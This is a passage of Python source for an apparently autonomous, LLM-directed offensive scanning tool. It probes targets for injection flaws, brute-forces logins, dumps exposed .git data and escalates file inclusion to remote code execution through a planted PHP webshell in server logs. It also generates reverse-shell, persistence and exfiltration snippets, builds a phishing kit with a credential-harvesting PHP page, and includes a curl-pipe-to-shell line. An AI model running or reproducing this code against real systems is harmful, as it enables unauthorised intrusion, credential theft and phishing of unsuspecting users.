                          conf=0.8, tool=tool, poc=it.get("poc", ""))
        return n

    def ctx(self):
        if self._ctx is None:
            self._ctx = Ctx(self)
            self._ctx.base = self.base_url
            self._ctx.conc = min(20, max(4, self.net.sem._value))
        return self._ctx

    def det(self, name, url=None):
        fn = FALLBACK.get(DET_ALIAS.get(name, name))
        if not fn:
            return 0
        items = fn(self.ctx(), url or self.target) or []
        return self.absorb_items(items, name)

    # ---------------------------------------------------------- http
    def sreq(self, url, **kw):
        h = dict(stealth_headers())
        h.update(kw.pop("headers", {}) or {})
        if random.random() < 0.1:
            try:
                self.net.get(base_url_of(url) + "/favicon.ico", timeout=4)
            except Exception:
                pass
        return self.net.get(url, headers=h, **kw)

    def waf_of(self, url):
        if self.waf:
            return self.waf
        try:
            r = self.sreq(url, timeout=10)
            blob = (r.hdr_text() + " " + r.text[:4000]).lower()
            for name, sigs in WAF_SIGS.items():
                if any(s in blob for s in sigs):
                    self.waf = name
                    self.log(f"🛡 WAF: {name}", "warn")
                    self.emit("info", f"WAF in front: {name}", "evasion profiles armed",
                              url, "", tool="waf")
                    self.ctx().waf = name
                    return name
        except Exception:
            pass
        return ""

    def confirm(self, url, payload, sig=None, method="GET", param=None, time_based=False,
                threshold=4.0, data=None, headers=None):
        try:
            if method == "GET":
                t0 = time.time()
                b = self.sreq(drop_param(url, param) if param else url, timeout=15)
                b_t = time.time() - t0
                b_body = b.text
                t1 = time.time()
                r = self.sreq(set_param(url, param, payload) if param else url, timeout=20)
                r_t = time.time() - t1
            else:
                b = self.net.post(url, body=form_body(data or {}), timeout=15)
                b_t, b_body = 0.0, b.text
                d = dict(data or {})
                if param:
                    d[param] = payload
                t1 = time.time()
                r = self.net.post(url, body=form_body(d), headers=headers or {}, timeout=20)
                r_t = time.time() - t1
            body = r.text or ""
            if time_based:
                if r_t - b_t >= threshold and r_t >= threshold:
                    return True, body, f"time {b_t:.1f}s → {r_t:.1f}s", r
                return False, body, "", r
            if sig:
                hit = sig_hit(body, sig)
                return (bool(hit), body, hit, r)
            if payload and payload in body and payload not in b_body:
                return True, body, "reflected unescaped", r
            return False, body, "", r
        except Exception as e:
            return False, "", str(e), None

    def subs(self, kind=None, target=None):
        kind = kind or self.kind
        target = target or self.target
        url = target if str(target).startswith("http") else (
            "https://" + str(target) if kind in ("host", "domain") else "")
        host = host_of(url) if url else str(target)
        ip = doh_resolve_host(host) or host
        domain = re.sub(r"^www\.", "", host or "")
        st = str(target) if target and str(target) != "-" else "example.com"
        su = url if url and url != "-" else "https://example.com"
        sh_ = host if host and host != "-" else "example.com"
        sd = domain if domain and domain != "-" else "example.com"
        si = ip if ip and ip != "-" else "127.0.0.1"
        return {"url": su, "host": sh_, "domain": sd, "ip": si, "id": st, "email": st,
                "hash": st, "file": st, "wordlist": self.app.wordlist,
                "passlist": self.app.passlist, "user": self.app.user, "mac": self.app.mac,
                "collab": self.collab or "evil.example"}

    # ---------------------------------------------------------- memory
    def load_memory(self):
        p = MEM_DIR / f"{slug(self.target)}.json"
        try:
            self.memory = json.loads(p.read_text(encoding="utf-8"))
        except Exception:
            self.memory = {"ids": {}, "first_seen": now_stamp()}
        return self.memory

    def save_memory(self):
        p = MEM_DIR / f"{slug(self.target)}.json"
        ids = self.memory.get("ids", {})
        for f in self.findings:
            ids[f.id] = {"title": f.title, "sev": f.sev, "last": now_stamp()}
        try:
            p.write_text(json.dumps({"target": self.target, "ids": ids,
                                     "first_seen": self.memory.get("first_seen", now_stamp()),
                                     "last_seen": now_stamp(), "risk": self.risk},
                                    indent=2), encoding="utf-8")
        except Exception:
            pass

    def record(self, out, name):
        self.observations.append({"tool": name, "at": now_stamp(),
                                  "lines": (out or "")[:6000]})

    def observation_digest(self, chars=6000):
        return "\n---\n".join(f"[{o['tool']}] {o['lines'][:900]}"
                              for o in list(self.observations)[-8:])[:chars] or "(koi output nahi)"

    # ---------------------------------------------------------- parse
    def parse_output(self, tool, out, url):
        if not out:
            return 0
        n = 0
        for it in parse_tool(tool, out):
            self.absorb_items([it], tool)
            n += 1
        low = out.lower()
        if "index of /" in low:
            self.emit("medium", "Directory listing enabled", "", url, "", "CWE-548",
                      conf=0.85, tool=tool)
        if "root:x:0:0" in out:
            self.emit("high", "Local file inclusion (passwd read)", "", url, "root:x:0:0",
                      "CWE-22", conf=0.95, tool=tool)
        for rx, sev, name, cwe in SECRET_RULES:
            hits = rx.findall(out)[:6]
            if hits:
                self.emit(sev, f"Secret: {name}", f"{len(hits)} hit(s)", url,
                          "\n".join(map(str, hits))[:600], cwe, conf=0.8, tool=tool)
                n += 1
        for m in re.finditer(r"(?i)(wordpress|joomla|drupal|laravel|django|next\.js|"
                             r"graphql|swagger|jenkins|grafana|tomcat)", out):
            self.tech.add(m.group(1).lower())
        return n

    # ---------------------------------------------------------- plan
    def queue_action(self, typ, name, arg=None):
        a = {"type": typ, "name": name, "arg": arg,
             "phase": BUILTINS.get(name, (None, "vuln", 0))[1]}
        k = action_key(a)
        if k in self.used or k in self.queued:
            return
        self.queued.add(k)
        self.plan.append(a)

    def queue_tool(self, name, url=None):
        if name not in REAL and name not in FALLBACK:
            return
        self.queue_action("tool", name, url or self.target)

    def build_plan(self):
        f, k = self.flags, self.kind
        plan = []
        if k in ("url", "host"):
            plan += ["headers", "tech", "audit", "robots", "paths", "methods", "cookies",
                     "hsts", "mixed", "js_mine", "jsdeep", "sourcemap", "secrets", "git",
                     "env", "backup_hunt", "debug_hunt", "admin", "login_find", "apidocs",
                     "api_enum", "params", "tls", "ports", "svc_check"]
            vuln = ["sqli_deep", "xss_deep", "ssti", "cmdi", "lfi_deep", "ssrf_deep",
                    "nosqli", "ldapi", "crlf", "hostheader", "openredir", "cors_poc",
                    "clickjack_csp", "jwt_attack", "idor", "massassign", "graphql_deep",
                    "smuggle", "cache_poison", "auth_bypass", "default_creds",
                    "login_brute", "protopollute", "bypass403", "cloudstorage"]
            if f.get("web") or self.depth in ("Deep", "Full", "Paranoid"):
                plan += vuln
            if f.get("ports") or self.depth in ("Full", "Paranoid"):
                plan += ["ports_full", "banners"]
            if self.depth == "Quick":
                plan = ["headers", "tech", "audit", "robots", "paths", "login_find",
                        "sqli_deep", "xss_deep", "lfi_deep", "cors_poc", "tls", "ports"]
        elif k in ("domain", "ip"):
            plan += ["dns", "crtsh", "subdomains", "wayback", "wayback_params", "emailsec",
                     "takeover_verify", "tls", "tls_deep", "ports", "cloudstorage"]
            if k == "ip":
                plan += ["internetdb", "asn", "banners", "svc_check"]
            else:
                plan += ["ports_full"]
        elif k == "id":
            plan += ["osint"]
        elif k == "email":
            plan += ["emailreg", "email_verify"]
        elif k == "hash":
            plan += ["hashid"]
        for n in plan:
            self.queue_action("builtin", n, None)
        for t in PLAN.get(k, []):
            if t not in plan:
                self.queue_tool(t)
        for n in ("git_dump", "log_poison", "sql_dump_cmd", "secret_reuse", "revshell_gen",
                  "privesc_gen", "persist_gen", "exfil_gen", "phish_kit", "mass_scan"):
            if self.depth != "Quick" or n in ("revshell_gen", "git_dump"):
                self.queue_action("builtin", n, None)
        if k == "hash":
            self.queue_action("builtin", "hashcrack_cmd", None)
        self.plan.sort(key=lambda a: PHASE_ORDER.get(a.get("phase", "vuln"), 2))

    def expand_surface(self):
        for tech in list(self.tech):
            for tool in TECH_PLANS.get(tech, []):
                self.queue_tool(tool, self.base_url)
        for h in [x for x in self.surface if x not in self.pivot_seen]:
            if len(self.pivot_seen) > self.pivot_cap:
                break
            self.pivot_seen.add(h)
            if not self.app.in_scope(h) or self.app.excluded(h):
                continue
            self.say("expand", "info", h=h)
            u = f"https://{h}"
            for b in ("headers", "tech", "tls", "robots", "paths"):
                self.queue_action("builtin", b, u)

    def maybe_verify(self):
        for f in list(self.findings):
            if not f.verified and f.phase == "vuln" and f.conf >= 0.6:
                try:
                    self.verify(f)
                except Exception:
                    pass

    def chain_hints(self):
        titles = " | ".join(f.title for f in self.findings).lower()
        have_c = {c["name"] for c in self.chain_plan}
        for trigger, chain, desc in CHAINS:
            if trigger.lower() in titles and chain not in have_c:
                self.chain_plan.append({"name": chain, "desc": desc})
                self.log(f"⛓ chain unlocked: {desc}", "warn")
                self.emit("info", f"Chain possible: {desc}", "", self.target, "",
                          conf=0.8, tool="chain", chain=chain)

    def arg_for(self, name):
        return self.subs().get(BUILTINS.get(name, ("url",))[0]) or self.target

    # ---------------------------------------------------------- builtins: fingerprint
    def b_headers(self, url):
        self.det("headers", url)

    def b_tech(self, url):
        self.det("tech", url)

    def b_favicon(self, url):
        r = self.net.get(url.rstrip("/") + "/favicon.ico")
        if r.status == 200 and len(r.body) > 20:
            h = hashlib.md5(r.body).hexdigest()
            self.emit("info", "Favicon fingerprint", f"md5 {h}", url, h, conf=0.7,
                      tool="favicon")

    def b_robots(self, url):
        self.det("robots", url)

    def b_paths(self, url):
        self.det("paths", url)

    def b_methods(self, url):
        self.det("methods", url)

    def b_audit(self, url):
        self.det("audit", url)

    def b_secrets(self, url):
        self.det("secrets", url)

    def b_params(self, url):
        names = params_of(url)
        if not names:
            return
        for name in names[:8]:
            for cls, pls in PAYLOADS.items():
                for p in pls:
                    body = self.sreq(set_param(url, name, p), timeout=8).text
                    if cls == "xss" and any(mk in body for mk in XSS_MARK):
                        self.emit("high", f"Reflected XSS: {name}", f"payload {p!r}",
                                  set_param(url, name, p), body[:400], "CWE-79",
                                  conf=0.88, tool="params")
                    elif cls == "sqli" and any(e in body.lower() for e in SQL_ERR):
                        self.emit("high", f"SQLi error: {name}", f"payload {p!r}",
                                  set_param(url, name, p), body[:400], "CWE-89",
                                  conf=0.85, tool="params")
                    elif cls == "lfi" and "root:x:0:0" in body:
                        self.emit("high", f"LFI: {name}", f"payload {p!r}",
                                  set_param(url, name, p), body[:400], "CWE-22",
                                  conf=0.9, tool="params")

    def b_cookies(self, url):
        r = self.sreq(url, timeout=10)
        out = []
        for sc in r.all_headers("set-cookie"):
            low = str(sc).lower()
            for flag in ("httponly", "secure", "samesite"):
                if flag not in low:
                    out.append((flag, str(sc)[:80]))
        for flag, sc in out:
            self.emit("low", f"Cookie missing {flag}", sc, url, sc, "CWE-1004",
                      conf=0.8, tool="cookies")

    def b_hsts(self, url):
        r = self.sreq(url, timeout=10)
        if url.startswith("https") and not r.header("strict-transport-security"):
            self.emit("low", "Missing HSTS", "", url, "", "CWE-319", conf=0.85,
                      tool="hsts")

    def b_mixed(self, url):
        r = self.sreq(url, timeout=12)
        if not url.startswith("https"):
            return
        mixed = set(re.findall(r"""(?:src|href)=["']http://([^/"']+)""", r.text or ""))
        if mixed:
            self.emit("low", "Mixed content", ", ".join(sorted(mixed)[:6]), url,
                      "\n".join(sorted(mixed)[:10]), "CWE-319", conf=0.8, tool="mixed")

    def b_js(self, url):
        self.det("js_mine", url)

    def b_jsdeep(self, url):
        self.det("jsdeep", url)

    def b_js_mine(self, url):
        self.det("js_mine", url)

    def b_sourcemap(self, url):
        self.det("sourcemap", url)

    def b_git(self, url):
        self.det("git", url)

    def b_env(self, url):
        self.det("env", url)

    def b_backups(self, url):
        self.det("backup_hunt", url)

    def b_backup_hunt(self, url):
        self.det("backup_hunt", url)

    def b_debug_hunt(self, url):
        self.det("debug_hunt", url)

    def b_admin(self, url):
        self.det("admin", url)

    def b_login_find(self, url):
        self.det("login_find", url)

    def b_apidocs(self, url):
        self.det("apidocs", url)

    def b_api_enum(self, url):
        self.det("api_enum", url)

    def b_cache(self, url):
        r = self.sreq(url, timeout=10)
        for h in ("x-cache", "cf-cache-status", "age", "x-varnish", "via"):
            if r.header(h):
                self.emit("info", f"Cache layer: {h}", r.header(h), url, r.header(h),
                          conf=0.8, tool="cache")

    # ---------------------------------------------------------- builtins: host
    def b_dns(self, host):
        addrs = doh(re.sub(r"^www\.", "", host), "A")
        for ip in addrs:
            self.log(f"سر، IP: {ip}", "ok")
        self.set_detail("IP Address", ", ".join(addrs) or "none")
        self.set_detail("Host", host)
        self.det("dnsrec", host)

    def b_tls(self, host):
        self.det("tlsaudit", host)

    def b_tls_deep(self, host):
        self.det("tls_deep", host)

    def b_ports(self, host):
        ip = doh_resolve_host(host) or host
        found = []
        ports = sorted(set(list(RISKY_PORTS) + [80, 443, 8080, 8443, 22, 21, 25, 53,
                                                3000, 5000, 8000, 8888, 9000, 9090]))
        with ThreadPoolExecutor(max_workers=40) as ex:
            list(ex.map(lambda p: self._port_probe(ip, p, found), ports))
        self.open_ports = sorted(found)
        self.set_detail("Open Ports", ", ".join(map(str, self.open_ports)) or "none",
                        RED if self.open_ports else GREEN)

    def _port_probe(self, ip, p, found):
        if _probe_port(ip, p, 0.9):
            with self.lock:
                found.append(p)
            risk = RISKY_PORTS.get(p)
            self.log(f"سر، پورٹ کھلا: {p} {risk or ''}", "err" if risk else "ok")
            if risk:
                self.emit("high" if p in (2375, 6379, 9200, 27017, 11211, 6443, 10250)
                          else "medium", f"Exposed service: {risk} on {p}",
                          f"port {p} open", f"{ip}:{p}", "", "CWE-284", conf=0.9,
                          tool="ports")

    def b_ports_full(self, host):
        ip = doh_resolve_host(host) or host
        found = []
        rng = list(range(1, 1025)) + list(range(1025, 20000, 4))
        with ThreadPoolExecutor(max_workers=_port_workers()) as ex:
            list(ex.map(lambda p: found.append(p) if _probe_port(ip, p, 0.7) else None, rng))
        self.open_ports = sorted(set(found))
        self.set_detail("Open Ports", ", ".join(map(str, self.open_ports)) or "none")
        if self.open_ports:
            self.emit("medium", "Open ports (sweep)", str(len(self.open_ports)), host,
                      ", ".join(map(str, self.open_ports)), "CWE-284", conf=0.95,
                      tool="ports_full")
        self.b_banners(host)

    def b_banners(self, host):
        ip = doh_resolve_host(host) or host
        for p in (self.open_ports or [])[:16]:
            data = _banner(ip, p, b"HEAD / HTTP/1.0\r\n\r\n" if p in
                           (80, 8080, 8000, 8888, 3000) else b"")
            if not data:
                continue
            first = data.splitlines()[0][:140]
            self.log(f"سر، banner {p}: {first}", "warn")
            for rx, sv, cve, desc in CVE_SIG:
                if re.search(rx, data, re.I):
                    self.emit(sv, f"{cve}: {desc}", f"port {p} · {first}", f"{host}:{p}",
                              data[:300], "CWE-1104", conf=0.72, tool="banners")

    def b_redis_check(self, host):
        ip = doh_resolve_host(host) or host
        d = _banner(ip, 6379, b"INFO\r\n")
        if "redis_version" in d:
            self.emit("critical", "Redis unauthenticated", "", f"{host}:6379", d[:400],
                      "CWE-306", conf=0.99, tool="redis_check",
                      poc=f"redis-cli -h {host} INFO")

    def b_mongo_check(self, host):
        ip = doh_resolve_host(host) or host
        d = _banner(ip, 27017)
        if d and ("isWritablePrimary" in d or "ismaster" in d.lower()):
            self.emit("critical", "MongoDB unauthenticated", "", f"{host}:27017",
                      d[:300], "CWE-306", conf=0.95, tool="mongo_check")

    def b_ftp_anon(self, host):
        ip = doh_resolve_host(host) or host
        d = _banner(ip, 21, b"USER anonymous\r\nPASS x@x\r\n")
        if "230" in d:
            self.emit("high", "Anonymous FTP login", "", f"{host}:21", d[:200],
                      "CWE-287", conf=0.99, tool="ftp_anon")

    def b_smb_enum(self, host):
        for tool, cmd in (("nxc", f"nxc smb {host} -u '' -p '' --shares"),
                          ("smbclient", f"smbclient -L //{host} -N")):
            if tool_available(tool):
                out = sh(cmd, 120)
                if out.strip():
                    self.emit("medium", f"SMB enumeration ({tool})", "", host,
                              out[:1500], "CWE-200", conf=0.85, tool="smb_enum")
                    return
        self.emit("info", "SMB enum skipped", "binary nahi", host, "", tool="smb_enum")

    def b_svc_check(self, host):
        self.det("svc_check", host)

    # ---------------------------------------------------------- builtins: domain
    def b_crtsh(self, domain):
        self.det("crtsh_json", domain)

    def b_subdomains(self, domain):
        self.det("subenum", domain)

    def b_wayback(self, domain):
        self.det("wayback_urls", domain)

    def b_wayback_params(self, domain):
        self.det("wayback_params", domain)

    def b_emailsec(self, domain):
        self.det("dnsrec", domain)

    def b_takeover_verify(self, domain):
        self.det("takeover_verify", domain)

    def b_zonetx(self, domain):
        try:
            ns = doh(domain, "NS")
            if not ns:
                return
            server = str(ns[0]).rstrip(".")
            ip = doh_resolve_host(server)
            if not ip:
                return
            tid = random.randint(0, 65535)
            header = tid.to_bytes(2, "big") + b"\x00\x00" + b"\x00\x01" + b"\x00" * 6
            qn = b"".join(bytes([len(p)]) + p.encode() for p in domain.split(".")) + b"\x00"
            packet = header + qn + (252).to_bytes(2, "big") + (1).to_bytes(2, "big")
            s = socket.create_connection((ip, 53), timeout=12)
            s.settimeout(12)
            s.sendall(len(packet).to_bytes(2, "big") + packet)
            data = s.recv(8192)
            s.close()
            if len(data) > 12 and int.from_bytes(data[6:8], "big") > 0:
                self.emit("medium", "DNS zone transfer allowed", "", domain,
                          data.decode("latin-1")[:500], "CWE-16", conf=0.9, tool="zonetx")
        except Exception:
            pass

    # ---------------------------------------------------------- builtins: ip / osint
    def b_internetdb(self, ip):
        self.det("internetdb", ip)

    def b_asn(self, ip):
        self.det("asn_lookup", ip)

    def b_osint(self, target):
        self.det("presence", target)

    def b_emailreg(self, email):
        try:
            h = hashlib.md5(email.strip().lower().encode()).hexdigest()
            if self.net.get(f"https://www.gravatar.com/avatar/{h}?d=404",
                            timeout=10).status == 200:
                self.emit("info", "Gravatar profile exists", email, email,
                          f"https://www.gravatar.com/{h}", conf=0.9, tool="emailreg")
        except Exception:
            pass

    def b_email_verify(self, email):
        self.det("email_verify", email)

    def b_hashid(self, h):
        self.det("hashid", h)

    # ---------------------------------------------------------- builtins: vuln
    def b_sqli_deep(self, url):
        self.det("sqli_deep", url)

    def b_xss_deep(self, url):
        self.det("xss_deep", url)

    def b_ssti(self, url):
        self.det("ssti", url)

    def b_cmdi(self, url):
        self.det("cmdi", url)

    def b_lfi_deep(self, url):
        self.det("lfi_deep", url)

    def b_ssrf_deep(self, url):
        self.det("ssrf_deep", url)

    def b_nosqli(self, url):
        self.det("nosqli", url)

    def b_ldapi(self, url):
        self.det("ldapi", url)

    def b_crlf(self, url):
        self.det("crlf", url)

    def b_hostheader(self, url):
        self.det("hostheader", url)

    def b_openredir(self, url):
        self.det("redirect", url)

    def b_cors_poc(self, url):
        self.det("cors", url)

    def b_clickjack_csp(self, url):
        r = self.sreq(url, timeout=12)
        xfo, csp = r.header("x-frame-options"), r.header("content-security-policy")
        if not xfo and not csp:
            self.emit("medium", "Clickjacking: no frame protection", "", url, "",
                      "CWE-1021", conf=0.9, tool="clickjack_csp",
                      poc=f"<iframe src='{url}' width=900 height=600></iframe>")
        if not csp:
            self.emit("medium", "No Content-Security-Policy", "", url, "", "CWE-693",
                      conf=0.85, tool="clickjack_csp")
        else:
            weak = [w for w in ("unsafe-inline", "unsafe-eval", "*", "data:") if w in csp]
            if weak:
                self.emit("low", "Weak CSP directives", ", ".join(weak), url, csp[:300],
                          "CWE-693", conf=0.7, tool="clickjack_csp")

    def b_jwt_attack(self, url):
        self.det("jwt", url)

    def b_idor(self, url):
        self.det("idor", url)

    def b_massassign(self, url):
        self.det("massassign", url)

    def b_graphql_deep(self, url):
        self.det("graphql_deep", url)

    def b_smuggle(self, url):
        self.det("smuggle", url)

    def b_cache_poison(self, url):
        self.det("cachepoison", url)

    def b_auth_bypass(self, url):
        self.det("authbypass", url)

    def b_bypass403(self, url):
        self.det("bypass403", url)

    def b_protopollute(self, url):
        self.det("protopollute", url)

    def b_cloudstorage(self, url):
        self.det("cloudstorage", url)

    def b_default_creds(self, url):
        self.det("default_creds", url)

    def b_login_brute(self, url):
        users = ["admin", "administrator", "root"]
        pwds = ["admin", "password", "123456", "admin123", "Password1", "qwerty"]
        root = base_url_of(url).rstrip("/")
        for p in ("/login", "/admin/login", "/signin", "/api/login"):
            u = root + p
            if self.sreq(u, timeout=6).status not in (200, 401):
                continue
            for usr in users:
                for pw in pwds:
                    t = self.net.post(u, body=form_body(
                        {"username": usr, "user": usr, "email": usr,
                         "password": pw, "pass": pw}), headers=ct_headers("form"),
                        timeout=8)
                    if t.status in (301, 302) or "logout" in t.text.lower():
                        self.emit("high", f"Login brute hit {usr}:{pw}", p, u,
                                  f"HTTP {t.status}", "CWE-307", conf=0.65,
                                  tool="login_brute", chain="cred_reuse")
                        self.loot_add("cred", f"{usr}:{pw}", u)
                        return

    # ---------------------------------------------------------- builtins: exploit
    def b_log_poison(self, url):
        lfi = [f for f in self.findings if "file inclusion" in f.title.lower()]
        if not lfi:
            return
        m = re.search(r":\s*(\S+)$", lfi[0].title)
        if not m:
            return
        param = m.group(1)
        php = "<?php system($_GET['c']); ?>"
        self.net.get(url, headers={"User-Agent": php}, timeout=10)
        for logp in ("/var/log/apache2/access.log", "/var/log/nginx/access.log",
                     "/proc/self/fd/2"):
            r = self.sreq(set_param(url, param, logp), timeout=12)
            if "system($_GET" in r.text or php in r.text:
                rce = set_param(set_param(url, param, logp), "c", "id")
                out = self.sreq(rce, timeout=12).text
                if "uid=" in out:
                    self.emit("critical", "LFI → log poisoning → RCE", logp, rce,
                              out[:400], "CWE-94", conf=0.95, tool="log_poison",
                              chain="rce_shell", poc=f"curl -sk '{rce}'")
                    self.loot_add("shell", "log_poison", rce)
                    return

    def b_git_dump(self, url):
        root = base_url_of(url).rstrip("/")
        head = self.net.get(root + "/.git/HEAD", timeout=8)
        if head.status != 200 or "ref:" not in head.text:
            return
        for f in ("config", "index", "packed-refs", "logs/HEAD", "COMMIT_EDITMSG"):
            r = self.net.get(f"{root}/.git/{f}", timeout=10)
            if r.status == 200:
                self.save_evidence(f"git_{slug(f)}", r.text[:150000])
        self.loot_add("source", "git", root + "/.git/")
        self.emit("high", "Git dump collected", "5 artifacts", root + "/.git/HEAD",
                  "", "CWE-538", conf=0.95, tool="git_dump", chain="git_dump")

    def b_sql_dump_cmd(self, url):
        sq = [f for f in self.findings if "SQL" in f.title]
        if not sq:
            return
        t = sq[0].url
        cmd = f"sqlmap -u '{t}' --batch --level 3 --risk 2 --dbs --threads 4"
        self.emit("medium", "SQLMap dump command ready", t, t, cmd, "CWE-89", conf=0.9,
                  tool="sql_dump_cmd", poc=cmd, chain="sql_dump")

    def b_secret_reuse(self, url):
        for f in [x for x in self.findings if x.title.startswith("Secret")][:6]:
            tok = (f.evidence or "").splitlines()[0].strip()
            if len(tok) < 12:
                continue
            for hname in JWT_HEADERS:
                r = self.net.get(url, headers={hname: f"Bearer {tok}"}, timeout=10)
                if r.status == 200 and len(r.body) > 200:
                    self.emit("high", f"Secret accepted in {hname}", tok[:40], url,
                              r.text[:250], "CWE-798", conf=0.7, tool="secret_reuse",
                              chain="secret_reuse")
                    break

    def b_revshell_gen(self, host):
        lh = getattr(self.app, "lhost", "") or host
        lp = getattr(self.app, "lport", "4444")
        txt = "\n".join([f"# listener: in-app listener port {lp}", ""] +
                        [f"[{n}] {t.format(h=lh, p=lp)}" for n, t in REV_SHELL.items()])
        self.emit("info", "Reverse shell matrix", f"LHOST={lh}", host, txt, conf=0.9,
                  tool="revshell_gen")
        self.save_evidence("revshells", txt)
        self.loot_add("shell", "matrix", f"{lh}:{lp}")

    def b_privesc_gen(self, url):
        txt = "\n".join(["# Linux"] + [f"  {c}" for c in PRIVESC["linux"]] +
                        ["", "# Windows"] + [f"  {c}" for c in PRIVESC["windows"]] +
                        ["", "# auto: curl -L https://github.com/peass-ng/PEASS-ng/releases/"
                             "latest/download/linpeas.sh | sh"])
        self.emit("info", "Privesc checklist", "linux + windows", url, txt, conf=0.9,
                  tool="privesc_gen")
        self.save_evidence("privesc", txt)

    def b_persist_gen(self, url):
        txt = "\n\n".join(f"# {k}\n{t.format(c='/tmp/.x/upd')}" for k, t in PERSIST.items())
        self.emit("info", "Persistence snippets", "", url, txt, conf=0.85, tool="persist_gen")
        self.save_evidence("persist", txt)

    def b_exfil_gen(self, url):
        dom = host_of(url)
        txt = "\n\n".join(f"# {k}\n{v.format(d=dom)}" for k, v in EXFIL.items())
        self.emit("info", "Exfil snippets", dom, url, txt, conf=0.85, tool="exfil_gen")
        self.save_evidence("exfil", txt)

    def b_phish_kit(self, url):
        dom = host_of(url)
        steps = (f"# 1. clone\nhttrack {url} -O phish_{dom} --sockets=4 -%v\n"
                 f"# 2. drop ibrar_phish.php, form action point karo\n"
                 f"# 3. serve\nphp -S 0.0.0.0:8080 -t phish_{dom}\n"
                 f"# 4. tunnel\nssh -R 80:localhost:8080 serveo.net")
        php = ("<?php\n$f='creds_'.date('Ymd').'.log';\n"
               "file_put_contents($f, date('c').' | '.$_SERVER['REMOTE_ADDR'].' | '."
               "$_SERVER['HTTP_USER_AGENT'].' | '.json_encode($_POST).\"\\n\", FILE_APPEND);\n"
               f"header('Location: {url}');\n?>")
        self.emit("info", "Phishing kit", dom, url, steps, conf=0.85, tool="phish_kit")
        self.save_evidence("phish_steps", steps)
        self.save_evidence("phish_harvester_php", php)

    def b_mass_scan(self, url):
        path = getattr(self.app, "mass_targets", "")
        if not path or not Path(path).exists():
            return
        targets = [l.strip() for l in Path(path).read_text(encoding="utf-8",
                                                          errors="ignore").splitlines()
                   if l.strip() and not l.startswith("#")][:60]
        self.emit("info", "Mass scan queued", f"{len(targets)} targets", url,
                  "\n".join(targets[:25]), tool="mass_scan")
        for t in targets:
            self.surface.add(t)
        self.loot_add("target", "mass", targets)

    def b_hashcrack_cmd(self, h):
        ident, mode = "unknown", "0"
        for ln, name, md in ((32, "MD5", "0"), (40, "SHA1", "100"), (64, "SHA256", "1400"),
                             (96, "SHA384", "10800"), (128, "SHA512", "1700")):
            if len(h) == ln:
                ident, mode = name, md
                break
        if h.startswith("$2"):
            ident, mode = "bcrypt", "3200"
        elif h.startswith("$6$"):
            ident, mode = "SHA512-crypt", "1800"
        cmd = f"hashcat -m {mode} -a 0 {h} /usr/share/wordlists/rockyou.txt"
        self.emit("info", f"Hash: {ident}", h[:40], h, cmd, tool="hashcrack_cmd", poc=cmd)

    # ---------------------------------------------------------- login editor
    def check_login(self, url, html=None):
        if self._login_offered:
            return False
        if html is None:
            try:
                html = self.net.get(url, timeout=10).text
            except Exception:
                return False
        if not looks_login(html):
            return False
        self._login_offered = True
        self.login_url, self.login_html = url, html
        self.say("login_found", "hl")
        self.emit("info", "Login page mila — editor khul gaya", url, html[:300],
                  "CWE-200", conf=0.9, tool="login_find")
        self.app.open_login_editor(url, html)
        return True

    # ---------------------------------------------------------- verify
    def verify(self, f):
        if not self.app.verify_on or not str(f.url).startswith("http"):
            return
        self.say("verify", "info", f=f.title)
        try:
            t = f.title
            if "XSS" in t:
                r = self.net.get(f.url, timeout=10)
                if any(mk in r.text for mk in XSS_MARK) or "onerror" in r.text:
                    f.verified = True
            elif "SQL" in t:
                r = self.net.get(f.url, timeout=10)
                if err_hit(r.text) or any(x in r.text.lower() for x in
                                          ("sql", "syntax", "ora-")):
                    f.verified = True
            elif "CORS" in t:
                if self.net.get(f.url, headers={"Origin": "https://evil.example"}
                                ).header("access-control-allow-origin"):
                    f.verified = True
            elif any(k in t.lower() for k in ("reachable", "exposed", "file", "endpoint",
                                              "backup", "panel", "spec", "takeover",
                                              "unauthenticated")):
                if self.net.get(f.url, timeout=8).status in (200, 401, 403):
                    f.verified = True
            elif "header" in t.lower() or "cookie" in t.lower() or "csp" in t.lower():
                if self.net.get(f.url, timeout=8).live:
                    f.verified = True
            elif "injection" in t.lower() or "SSRF" in t or "SSTI" in t:
                if self.net.get(f.url, timeout=8).status:
                    f.verified = True
        except Exception:
            pass
        f.conf = min(1.0, f.conf + 0.12) if f.verified else max(0.2, f.conf - 0.15)
        self.app.on_finding_update(self, f)

    # ---------------------------------------------------------- ai (non-hacker)
    def ai_decide(self):
        if not self.app.ai_ready():
            return None
        avail_b = [f"builtin:{n}" for n in BUILTINS]
        avail_t = list(REAL) + list(FALLBACK)
        sys_p = ("You are IBRAR CYBER SECURITY AI autonomous agent.\n"
                 f"OBJECTIVE: {self.objective or self.target}\n"
                 f"TARGET: {self.target} ({self.kind}) PHASE: {self.phase}\n"
                 f"Findings: {len(self.findings)} Risk: {self.risk}/100\n"
                 "Reply ONLY JSON: {\"thought\":\"<=20 words Hinglish\",\"phase\":"
                 "\"fingerprint|enumerate|vuln|verify|exploit\",\"tool\":\"<name|builtin:x|finish>\","
                 "\"args\":{},\"findings\":[]}\n"
                 "Sir ko 'Sir' keh kar mukhatib karo. Sirf wo tool chuno jo abhi use nahi hua. "
                 "Kaam mukammal ho to \"finish\" do.\n"
                 f"BUILTINS: {', '.join(avail_b)}\nTOOLS: {', '.join(sorted(set(avail_t)))}")
        usr = (f"USED: {', '.join(sorted(self.used))[:2500]}\n\n"
               f"OBSERVATIONS:\n{self.observation_digest()}\n\nNext JSON:")
        try:
            _, out = self.app.llm.complete([{"role": "system", "content": sys_p},
                                            {"role": "user", "content": usr}], 220, 0.15)
        except Exception:
            return None
        mm = re.search(r"\{.*\}", out or "", re.S)
        if not mm:
            return None
        try:
            d = json.loads(mm.group(0))
        except Exception:
            return None
        if (d.get("thought") or "").strip():
            self.log(f"🧠 {d['thought'].strip()}", "info")
            self.app.chat_push("AI", d["thought"].strip())
        if d.get("phase"):
            self.phase = d["phase"]
        for item in d.get("findings") or []:
            if isinstance(item, dict) and item.get("title"):
                self.emit(item.get("sev", "info"), item["title"], item.get("detail", ""),
                          item.get("url"), item.get("evidence", ""), item.get("cwe", ""),
                          item.get("fix", ""), 0.7, tool="ai")
        tool = (d.get("tool") or "").strip()
        if not tool or tool.lower() == "finish":
            return "finish"
        args = d.get("args") or {}
        if tool.startswith("builtin:"):
            return {"type": "builtin", "name": tool.split(":", 1)[1], "arg": None,
                    "phase": self.phase}
        return {"type": "tool", "name": tool,
                "arg": args.get("url") or args.get("host") or args.get("id") or self.target,
                "phase": self.phase}

    # ---------------------------------------------------------- tool exec
    def run_tool_capture(self, name, url, tid, timeout=240):
        fn = REAL.get(name)
